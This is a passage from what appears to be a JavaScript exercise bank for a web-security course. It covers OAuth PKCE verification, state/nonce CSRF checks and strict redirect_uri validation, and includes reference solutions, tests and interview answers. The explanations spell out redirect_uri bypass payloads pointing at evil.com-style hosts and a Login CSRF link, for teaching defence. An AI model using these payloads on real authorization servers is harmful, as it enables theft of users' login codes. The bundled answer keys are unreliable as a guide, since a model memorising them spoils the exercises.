  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}

/**
 * @param {string} codeVerifier
 * @param {string} storedChallenge
 * @param {string} method
 */
function verifyPkceChallenge(codeVerifier, storedChallenge, method) {
  // Implement RFC 7636 PKCE S256 verifier
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _base64UrlEncodeBytes(bytes) {
  const ALPHA = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const b0 = bytes[i], h1 = i + 1 < bytes.length, h2 = i + 2 < bytes.length;
    const b1 = h1 ? bytes[i + 1] : 0, b2 = h2 ? bytes[i + 2] : 0;
    const t = (b0 << 16) | (b1 << 8) | b2;
    out += ALPHA[(t >> 18) & 0x3f] + ALPHA[(t >> 12) & 0x3f];
    if (h1) out += ALPHA[(t >> 6) & 0x3f];
    if (h2) out += ALPHA[t & 0x3f];
  }
  return out;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}

function verifyPkceChallenge(codeVerifier, storedChallenge, method) {
  if (method !== 'S256') {
    return { verified: false, reason: 'PLAIN_DOWNGRADE_FORBIDDEN', computedChallenge: null };
  }
  if (typeof codeVerifier !== 'string' || codeVerifier.length < 43 || codeVerifier.length > 128 || !/^[A-Za-z0-9._~-]+$/.test(codeVerifier)) {
    return { verified: false, reason: 'INVALID_VERIFIER_FORMAT', computedChallenge: null };
  }
  const computedChallenge = _base64UrlEncodeBytes(_sha256Bytes(_utf8Bytes(codeVerifier)));
  const target = storedChallenge || '';
  let diff = computedChallenge.length ^ target.length;
  const maxL = Math.max(computedChallenge.length, target.length);
  for (let i = 0; i < maxL; i++) {
    const ca = computedChallenge.length > 0 ? computedChallenge.charCodeAt(i % computedChallenge.length) : 0;
    const cb = target.length > 0 ? target.charCodeAt(i % target.length) : 0;
    diff |= ca ^ cb;
  }
  if (diff !== 0) {
    return { verified: false, reason: 'CHALLENGE_MISMATCH', computedChallenge };
  }
  return { verified: true, reason: 'OK', computedChallenge };
}`,
      hints: [
        'Reject <code>method !== "S256"</code> first, then validate RFC 7636 verifier length (43–128) and character set.',
        'Compute <code>_base64UrlEncodeBytes(_sha256Bytes(_utf8Bytes(codeVerifier)))</code> and compare in constant time.'
      ],
      tests: [
        {
          description: 'Matches official RFC 7636 Appendix B S256 test vector',
          input: ['dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk', 'E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM', 'S256'],
          expected: { verified: true, reason: 'OK', computedChallenge: 'E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM' }
        },
        {
          description: 'Blocks plain downgrade attack even if verifier equals challenge',
          input: ['nexus_pkce_verifier_secret_entropy_43_chars_ok', 'nexus_pkce_verifier_secret_entropy_43_chars_ok', 'plain'],
          expected: { verified: false, reason: 'PLAIN_DOWNGRADE_FORBIDDEN', computedChallenge: null }
        },
        {
          description: 'Rejects forged code_verifier with CHALLENGE_MISMATCH',
          input: ['nexus_pkce_verifier_secret_entropy_43_chars_no', 'ecmeCVP7A0GWxV0YJtvVMwpm17ViLmA25i_4MgqvAjY', 'S256'],
          expected: { verified: false, reason: 'CHALLENGE_MISMATCH', computedChallenge: 'd8lT358xYt6TB3_3SHikJQRELiYBdp0V0lzmYVyT9tU' }
        }
      ]
    },
    {
      id: 'sec-19',
      title: 'OAuth 2.0 State CSRF & OIDC Nonce Replay Validator',
      tier: 'Tier 3: OAuth 2.0, OIDC, PKCE & Identity Federation',
      difficulty: 'Intermediate',
      xp: 125,
      conceptExplanation: `<h4>Defending OAuth Callback Endpoints Against Login CSRF &amp; Mix-Up</h4>
<p>Even with HTTPS, an OAuth callback <code>/auth/callback?code=...&amp;state=...</code> is vulnerable to <strong>Login CSRF</strong>: an attacker initiates login under their own account, pauses before exchanging the code, and tricks a victim into visiting the callback URL—logging the victim silently into the attacker's account to harvest saved payment methods or history!</p>
<ul>
  <li><strong><code>state</code> Parameter:</strong> Cryptographically random per-auth-attempt token bound inside an <code>HttpOnly</code> session/cookie on initiation, single-use (consumed on first callback) and short-lived (e.g., 5–10 minutes).</li>
  <li><strong><code>nonce</code> Parameter (OIDC):</strong> Server-generated secret bound into the signed ID Token claim so swapped or replayed ID tokens are rejected.</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: OIDC LoginState Object Validation in Auth Callback Microflow',
        explanation: 'Never skip state lookup on the OIDC callback deeplink microflow; verify the incoming state against the persistent LoginState entity, check expiry, delete it atomically (single-use), and compare ID token nonce.'
      },
      interviewQuestion: {
        targetFirms: 'Auth0, Okta, Shopify, Meta',
        question: 'Explain Login CSRF on an OAuth 2.0 callback URL and how state and nonce protect distinct layers.',
        whatInterviewerExpects: 'State binds the authorization response to the specific browser session cookie initiating it (preventing an attacker from forcing their code onto a victim); nonce binds the returned ID token to the authorization request inside the cryptographically signed JWT payload.',
        trapToAvoid: 'Putting static client IDs or unverified user IDs in state, or reusing the same state across retries.',
        modelAnswer: '<p>In <strong>Login CSRF</strong>, an attacker tricks the victim browser into redeeming the attacker auth code on <code>/callback</code> so the victim acts inside the attacker account. A per-attempt secret <code>state</code> stored in the victim session proves the callback belongs to the browser that began the flow. Separately, OIDC <code>nonce</code> sits inside the signed ID Token to stop token replay and mix-up.</p>'
      },
      beginnerGuide: [
        "<h4>Why OAuth <code>state</code> and OIDC <code>nonce</code> Exist</h4>",
        "<p>When your identity provider redirects the user back to <code>/auth/callback?code=XYZ</code>, how does your app know the user actually started that login—instead of a hacker tricking the victim into clicking a pre-crafted callback link carrying the <em>hacker's</em> login code?</p>",
        "<h4>Real-World Attacks Without <code>state</code> &amp; <code>nonce</code></h4>",
        "<ul>",
        "  <li><strong>Login CSRF:</strong> An attacker logs in as themselves, stops right before hitting <code>/callback</code>, and embeds <code>https://nexustrade.io/auth/callback?code=ATTACKER_CODE</code> inside a hidden link. The victim clicks it, gets silently logged into the <em>attacker's</em> NexusTrade account, and deposits funds or enters payment cards that the attacker now owns!</li>",
        "  <li><strong>ID Token Replay:</strong> Without a single-use OIDC <code>nonce</code> baked into the signed JWT, an old captured ID token could be replayed onto another login session.</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Mint fresh CSPRNG <code>state</code> and <code>nonce</code> at login start:</strong> Bind both to the user's current browser session with a short TTL (5–10 min).</li>",
        "  <li><strong>Send <code>state</code> &amp; <code>nonce</code> to the IdP:</strong> The IdP echoes <code>state</code> in the callback query and embeds <code>nonce</code> inside the signed OIDC ID Token.</li>",
        "  <li><strong>Verify callback atomically:</strong> Require constant-time <code>state</code> match, check expiration, verify it has not already been consumed, and mark it used immediately (single-use!).</li>",
        "  <li><strong>Verify ID Token <code>nonce</code>:</strong> Confirm the signed ID Token's <code>nonce</code> matches the stored browser session's <code>nonce</code>.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix OIDC/SAML modules create a <code>LoginState</code> / <code>AuthRequest</code> object tied to the anonymous Mendix session. Developers writing custom callback deeplinks must retrieve and delete that object atomically on callback—never skipping <code>state</code> checks for \"easier debugging\".",
        inFullStack: "Full-stack Next.js/Express Auth BFFs store <code>{ state, nonce, codeVerifier, expiresAt }</code> in Redis under a one-time key (deleted with <code>GETDEL</code>) paired with an <code>HttpOnly; SameSite=Lax</code> transaction cookie.",
        mentalBridge: "<code>state</code> locks the OAuth redirect back to the exact browser session that asked for it; <code>nonce</code> locks the signed OIDC ID Token inside that exact request."
      },
      realtimeExample: {
        title: "NexusTrade Atomic Redis <code>GETDEL</code> OAuth Callback Guard",
        scenario: "When Okta/Entra redirects back to <code>GET /auth/callback</code>, NexusTrade consumes the stored transaction state atomically with Redis <code>GETDEL</code> so a race-condition replay of the same callback URL fails.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export async function consumeOAuthState(redis, browserTxCookie, queryState, idTokenNonce) {",
          "  if (!browserTxCookie || !queryState) throw new Error('MISSING_STATE');",
          "  // Atomically fetch AND delete so callback replay cannot race",
          "  const raw = await redis.getdel(`oauth:tx:${browserTxCookie}`);",
          "  if (!raw) throw new Error('STATE_EXPIRED_OR_REPLAYED');",
          "",
          "  const tx = JSON.parse(raw);",
          "  const a = Buffer.from(tx.state);",
          "  const b = Buffer.from(queryState);",
          "  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {",
          "    throw new Error('STATE_CSRF_MISMATCH');",
          "  }",
          "  if (tx.nonce !== idTokenNonce) {",
          "    throw new Error('OIDC_NONCE_MISMATCH');",
          "  }",
          "  return tx;",
          "}"
        ].join('\n'),
        walkthrough: "Binding the Redis lookup to an <code>HttpOnly</code> browser transaction cookie prevents an attacker from guessing or injecting their own state token into a victim session, while <code>redis.getdel</code> eliminates TOCTOU replay races."
      },
      interviewQuestions: [
        {
          targetFirms: "Auth0, Okta, Shopify, Meta",
          question: "Explain Login CSRF on an OAuth 2.0 callback URL and how state and nonce protect distinct layers.",
          whatInterviewerExpects: "State binds the authorization response to the specific browser session cookie initiating it (preventing an attacker from forcing their code onto a victim); nonce binds the returned ID token to the authorization request inside the cryptographically signed JWT payload.",
          trapToAvoid: "Putting static client IDs or unverified user IDs in state, or reusing the same state across retries.",
          modelAnswer: "<p>In <strong>Login CSRF</strong>, an attacker tricks the victim browser into redeeming the attacker auth code on <code>/callback</code> so the victim acts inside the attacker account. A per-attempt secret <code>state</code> stored in the victim session proves the callback belongs to the browser that began the flow. Separately, OIDC <code>nonce</code> sits inside the signed ID Token to stop token replay and mix-up.</p>"
        },
        {
          targetFirms: "Auth0, Okta, Shopify",
          question: "If a React app connects to multiple OAuth providers (e.g., Google AND corporate Okta), what is an OAuth Mix-Up Attack and how does <code>state</code> or <code>iss</code> prevent it?",
          whatInterviewerExpects: "A compromised IdP redirects the victim callback carrying a legitimate code from another IdP, tricking the client into exchanging the code at the wrong token endpoint; mitigating via per-IdP callback URLs or RFC 9207 <code>iss</code> verification + provider-bound <code>state</code>.",
          trapToAvoid: "Sharing one generic <code>/callback</code> handler that guesses which IdP responded without storing expected <code>issuer</code> inside the <code>state</code> transaction.",
          modelAnswer: "<p>In an <strong>OAuth Mix-Up Attack</strong>, a malicious authorization server tricks the client into sending a victim's honest Google authorization code to the attacker's token endpoint. Bind the expected <code>issuer</code> inside the server-side <code>state</code> transaction (or use distinct per-provider redirect URIs) and verify RFC 9207 <code>iss</code> on the callback.</p>"
        },
        {
          targetFirms: "Meta, Stripe",
          question: "Can you encode a post-login redirect destination (like <code>/portfolio/orders</code>) inside the OAuth <code>state</code> parameter safely?",
          whatInterviewerExpects: "Never trust a raw redirect URL from an unsigned query param; store the validated relative <code>returnTo</code> path server-side inside the Redis session keyed by random <code>state</code>, or sign it and validate relative-only paths on exit.",
          trapToAvoid: "Base64-decoding a raw <code>state.nextUrl</code> and calling <code>res.redirect(nextUrl)</code> (creates an Open Redirect!).",
          modelAnswer: "<p>Never put raw unverified URLs inside client-controlled <code>state</code>. Keep <code>state</code> an opaque CSPRNG nonce and store the pre-validated relative <code>returnTo</code> path inside your server-side Redis transaction record (and still re-validate it starts with a single <code>/</code> before redirecting).</p>"
        }
      ],
      problemStatement: `<p>Implement <code>validateOAuthCallback(sessionBinding, callbackParams, nowSec)</code>.</p>
<ul>
  <li><code>sessionBinding</code>: <code>{ expectedState, expectedNonce, issuedAtSec, maxAgeSec, consumedStates }</code></li>
  <li><code>callbackParams</code>: <code>{ state, code, nonceFromIdToken }</code></li>
  <li>Constant-time helper for string equality. Check rules in exact order:
    <ol>
      <li>If <code>!sessionBinding || !callbackParams || !callbackParams.code</code> → <code>{ ok: false, error: 'MISSING_CALLBACK_DATA' }</code>.</li>
      <li>If <code>nowSec &gt; sessionBinding.issuedAtSec + sessionBinding.maxAgeSec</code> → <code>{ ok: false, error: 'STATE_EXPIRED' }</code>.</li>
      <li>If <code>(sessionBinding.consumedStates || []).includes(callbackParams.state)</code> → <code>{ ok: false, error: 'STATE_REPLAYED' }</code>.</li>
      <li>Constant-time compare <code>callbackParams.state</code> vs <code>sessionBinding.expectedState</code> (mismatch → <code>'STATE_CSRF_MISMATCH'</code>).</li>
      <li>Constant-time compare <code>callbackParams.nonceFromIdToken</code> vs <code>sessionBinding.expectedNonce</code> (mismatch → <code>'NONCE_MISMATCH'</code>).</li>
    </ol>
  </li>
  <li>On success return <code>{ ok: true, error: null }</code>.</li>
</ul>`,
      functionName: 'validateOAuthCallback',
      starterCode: `/**
 * @param {Object} sessionBinding
 * @param {Object} callbackParams
 * @param {number} nowSec
 */
function validateOAuthCallback(sessionBinding, callbackParams, nowSec) {
  // Implement OAuth state CSRF + OIDC nonce replay validation
}`,
      referenceSolution: `function _ctEqual(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  let diff = a.length ^ b.length;
  const maxL = Math.max(a.length, b.length);
  for (let i = 0; i < maxL; i++) {
    const ca = a.length > 0 ? a.charCodeAt(i % a.length) : 0;
    const cb = b.length > 0 ? b.charCodeAt(i % b.length) : 0;
    diff |= ca ^ cb;
  }
  return diff === 0;
}

function validateOAuthCallback(sessionBinding, callbackParams, nowSec) {
  if (!sessionBinding || !callbackParams || !callbackParams.code || !callbackParams.state) {
    return { ok: false, error: 'MISSING_CALLBACK_DATA' };
  }
  if (nowSec > sessionBinding.issuedAtSec + sessionBinding.maxAgeSec) {
    return { ok: false, error: 'STATE_EXPIRED' };
  }
  if (Array.isArray(sessionBinding.consumedStates) && sessionBinding.consumedStates.includes(callbackParams.state)) {
    return { ok: false, error: 'STATE_REPLAYED' };
  }
  if (!_ctEqual(callbackParams.state, sessionBinding.expectedState)) {
    return { ok: false, error: 'STATE_CSRF_MISMATCH' };
  }
  if (!_ctEqual(callbackParams.nonceFromIdToken, sessionBinding.expectedNonce)) {
    return { ok: false, error: 'NONCE_MISMATCH' };
  }
  return { ok: true, error: null };
}`,
      hints: [
        'Use a constant-time string equality helper on both <code>state</code> and <code>nonceFromIdToken</code>.',
        'Enforce TTL expiry and single-use replay detection before comparing cryptographic values.'
      ],
      tests: [
        {
          description: 'Approves matching single-use state and OIDC nonce within maxAge',
          input: [
            { expectedState: 'st_9x8y7z', expectedNonce: 'nn_4a5b6c', issuedAtSec: 1700000000, maxAgeSec: 300, consumedStates: ['st_old'] },
            { state: 'st_9x8y7z', code: 'auth_code_1', nonceFromIdToken: 'nn_4a5b6c' },
            1700000120
          ],
          expected: { ok: true, error: null }
        },
        {
          description: 'Blocks reused state to prevent replay attacks',
          input: [
            { expectedState: 'st_9x8y7z', expectedNonce: 'nn_4a5b6c', issuedAtSec: 1700000000, maxAgeSec: 300, consumedStates: ['st_9x8y7z'] },
            { state: 'st_9x8y7z', code: 'auth_code_1', nonceFromIdToken: 'nn_4a5b6c' },
            1700000120
          ],
          expected: { ok: false, error: 'STATE_REPLAYED' }
        },
        {
          description: 'Rejects forged Login CSRF callback with mismatched state',
          input: [
            { expectedState: 'st_victim_1', expectedNonce: 'nn_1', issuedAtSec: 1700000000, maxAgeSec: 300, consumedStates: [] },
            { state: 'st_attacker', code: 'auth_code_evil', nonceFromIdToken: 'nn_1' },
            1700000050
          ],
          expected: { ok: false, error: 'STATE_CSRF_MISMATCH' }
        }
      ]
    },
    {
      id: 'sec-20',
      title: 'Strict OAuth Redirect URI Validator (Open-Redirect Defense)',
      tier: 'Tier 3: OAuth 2.0, OIDC, PKCE & Identity Federation',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>How Loose <code>redirect_uri</code> Matching Leaks Authorization Codes</h4>
<p>One of the highest-bounty OAuth bugs in history comes from substring, prefix, or regex matching on <code>redirect_uri</code>. If an Authorization Server accepts prefixes of <code>https://app.nexustrade.io/callback</code> or wildcards like <code>*.nexustrade.io</code>, attackers bypass validation via:</p>
<ul>
  <li><strong>Domain Suffix Trap:</strong> <code>https://app.nexustrade.io.attacker.tld/callback</code> matches <code>startsWith()</code>!</li>
  <li><strong><code>@</code> Userinfo Trick:</strong> <code>https://app.nexustrade.io@attacker.tld/callback</code> parses userinfo as <code>app.nexustrade.io</code> and connects to host <code>attacker.tld</code>!</li>
  <li><strong>Path Traversal &amp; Fragments:</strong> <code>https://app.nexustrade.io/callback/../open-redirect?to=evil.com#leak</code> redirects the auth <code>code</code> to a legacy open redirect endpoint!</li>
</ul>
<p><strong>RFC 9700 Mandate:</strong> Exact byte-for-byte string equality against a pre-registered HTTPS allowlist (loopback <code>http://localhost</code> / <code>http://127.0.0.1</code> only for native apps), rejecting fragments, userinfo, and dot segments.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Whitelisting Exact /oauth/v2/callback Endpoints in IdP Config',
        explanation: 'Never enable wildcard redirect URIs in Okta, Azure Entra ID, or Mendix OIDC configurations; register the exact canonical HTTPS callback path per environment.'
      },
      interviewQuestion: {
        targetFirms: 'HackerOne, Bugcrowd, Okta, Google',
        question: 'List three bypass techniques against naive redirect_uri prefix checks and explain what RFC 9700 mandates instead.',
        whatInterviewerExpects: '(1) Subdomain-lookalike domain suffix (app.com.evil.com); (2) @ userinfo host confusion (https://app.com@evil.com); (3) dot-segment traversal (/cb/../leak) or fragment leaks. RFC 9700 mandates exact string matching against registered URIs without wildcards.',
        trapToAvoid: 'Using startsWith(registeredUri) or unanchored regexes without checking URL structure.',
        modelAnswer: '<p>Prefix checks are defeated by <code>https://app.com.evil.com</code>, <code>https://app.com@evil.com</code> (where <code>@</code> splits userinfo from true host), and path traversal like <code>/callback/../redir</code>. <strong>RFC 9700</strong> requires exact string comparison against pre-registered URIs (no wildcards), rejecting userinfo, fragments, and unnormalized dot segments.</p>'
      },
      beginnerGuide: [
        "<h4>Why Strict OAuth Redirect URI Validation Exists</h4>",
        "<p>After a user approves login on Okta or Google, the Authorization Server redirects their browser back to the app's <code>redirect_uri</code> carrying the secret authorization <code>code</code> (or token) in the query string. If an attacker can tamper with <code>redirect_uri</code> to point to <code>evil.com</code>, your login server hands the user's keys straight to the attacker!</p>",
        "<h4>Real-World Attacks Against Loose Redirect Matching</h4>",
        "<p>Bug bounty hunters routinely earn five-figure payouts bypassing sloppy <code>redirect_uri.startsWith(\"https://app.nexustrade.io\")</code> or wildcard checks:</p>",
        "<ul>",
        "  <li><strong>Domain suffix trap:</strong> <code>https://app.nexustrade.io.evil.com/callback</code> starts with your domain string, yet routes to <code>evil.com</code>!</li>",
        "  <li><strong>Userinfo <code>@</code> confusion:</strong> <code>https://app.nexustrade.io@evil.com/callback</code> puts your domain in the username field and sends traffic to host <code>evil.com</code>.</li>",
        "  <li><strong>Path traversal &amp; fragments:</strong> <code>/callback/../../open-redirect?to=evil.com</code> bounces the code through an unauthenticated open redirect on your own domain.</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Reject wildcards &amp; non-HTTPS schemes:</strong> Require <code>https:</code> (allowing <code>http://localhost</code> only when explicitly configured for local dev).</li>",
        "  <li><strong>Parse structurally &amp; forbid tricks:</strong> Reject embedded credentials (<code>username</code>/<code>password</code>), URL fragments (<code>#</code>), and unnormalized dot segments (<code>..</code> / <code>.</code>).</li>",
        "  <li><strong>Exact canonical string equality:</strong> Compare against a pre-registered exact allowlist—no prefix, suffix, or substring matching (RFC 9700).</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "When configuring Mendix SAML20 or OIDC IdP apps in Azure Entra ID / Okta, never register wildcard redirect URIs like <code>https://*.nexustrade.io/*</code>. Register the exact production callback endpoint <code>https://portal.nexustrade.io/oauth/v2/callback</code>.",
        inFullStack: "Full-stack OAuth Authorization Servers enforce RFC 9700 exact-match validation (rejecting <code>userinfo</code>, fragments, traversal segments, and unnormalized ports) against per-client registered URI sets.",
        mentalBridge: "An OAuth <code>redirect_uri</code> is not a flexible prefix pattern—it is an exact cryptographic destination address where authorization codes are delivered."
      },
      realtimeExample: {
        title: "NexusTrade OAuth Authorization Server Redirect URI Guard",
        scenario: "Before rendering the consent screen on <code>GET /oauth/authorize</code>, NexusTrade's OAuth server checks the requested <code>redirect_uri</code> against the client's registered exact allowlist.",
        code: [
          "export function assertValidRedirectUri(registeredUris, requestedUri) {",
          "  if (typeof requestedUri !== 'string' || requestedUri.includes('#')) {",
          "    throw new Error('INVALID_REDIRECT_URI');",
          "  }",
          "  let parsed;",
          "  try {",
          "    parsed = new URL(requestedUri);",
          "  } catch {",
          "    throw new Error('MALFORMED_REDIRECT_URI');",
          "  }",
          "  if (parsed.protocol !== 'https:' || parsed.username || parsed.password) {",
          "    throw new Error('UNSAFE_REDIRECT_URI_COMPONENTS');",
          "  }",
          "  // Reject unnormalized dot segments before exact comparison",
          "  if (requestedUri.includes('/../') || requestedUri.includes('/./')) {",
          "    throw new Error('DOT_SEGMENT_NOT_ALLOWED');",
          "  }",
          "  if (!registeredUris.includes(requestedUri)) {",
          "    throw new Error('UNREGISTERED_REDIRECT_URI');",
          "  }",
          "  return requestedUri;",
          "}"
        ].join('\n'),
        walkthrough: "Notice the defense-in-depth sequence: reject fragments (<code>#</code>) which can confuse fragment-mode leaks, reject <code>@</code> userinfo credentials, forbid dot segments, and enforce exact equality against the client's registered URI list."
      },
      interviewQuestions: [
        {
          targetFirms: "HackerOne, Bugcrowd, Okta, Google",
          question: "List three bypass techniques against naive redirect_uri prefix checks and explain what RFC 9700 mandates instead.",
          whatInterviewerExpects: "(1) Subdomain-lookalike domain suffix (app.com.evil.com); (2) @ userinfo host confusion (https://app.com@evil.com); (3) dot-segment traversal (/cb/../leak) or fragment leaks. RFC 9700 mandates exact string matching against registered URIs without wildcards.",
          trapToAvoid: "Using startsWith(registeredUri) or unanchored regexes without checking URL structure.",
          modelAnswer: "<p>Prefix checks are defeated by <code>https://app.com.evil.com</code>, <code>https://app.com@evil.com</code> (where <code>@</code> splits userinfo from true host), and path traversal like <code>/callback/../redir</code>. <strong>RFC 9700</strong> requires exact string comparison against pre-registered URIs (no wildcards), rejecting userinfo, fragments, and unnormalized dot segments.</p>"
        },
        {
          targetFirms: "HackerOne, Bugcrowd, Okta",
          question: "Even with strict exact-match <code>redirect_uri</code> on the IdP, how can an Open Redirect anywhere else on <code>app.nexustrade.io</code> still leak OAuth tokens?",
          whatInterviewerExpects: "If <code>redirect_uri</code> allows any path or if the callback redirects via an unvalidated <code>?next=</code> parameter, or via a path traversal/open-redirect page carrying the <code>Referrer</code> header, the code/fragment leaks to the third-party site.",
          trapToAvoid: "Thinking exact <code>redirect_uri</code> matching eliminates open-redirect chains on your own callback handler.",
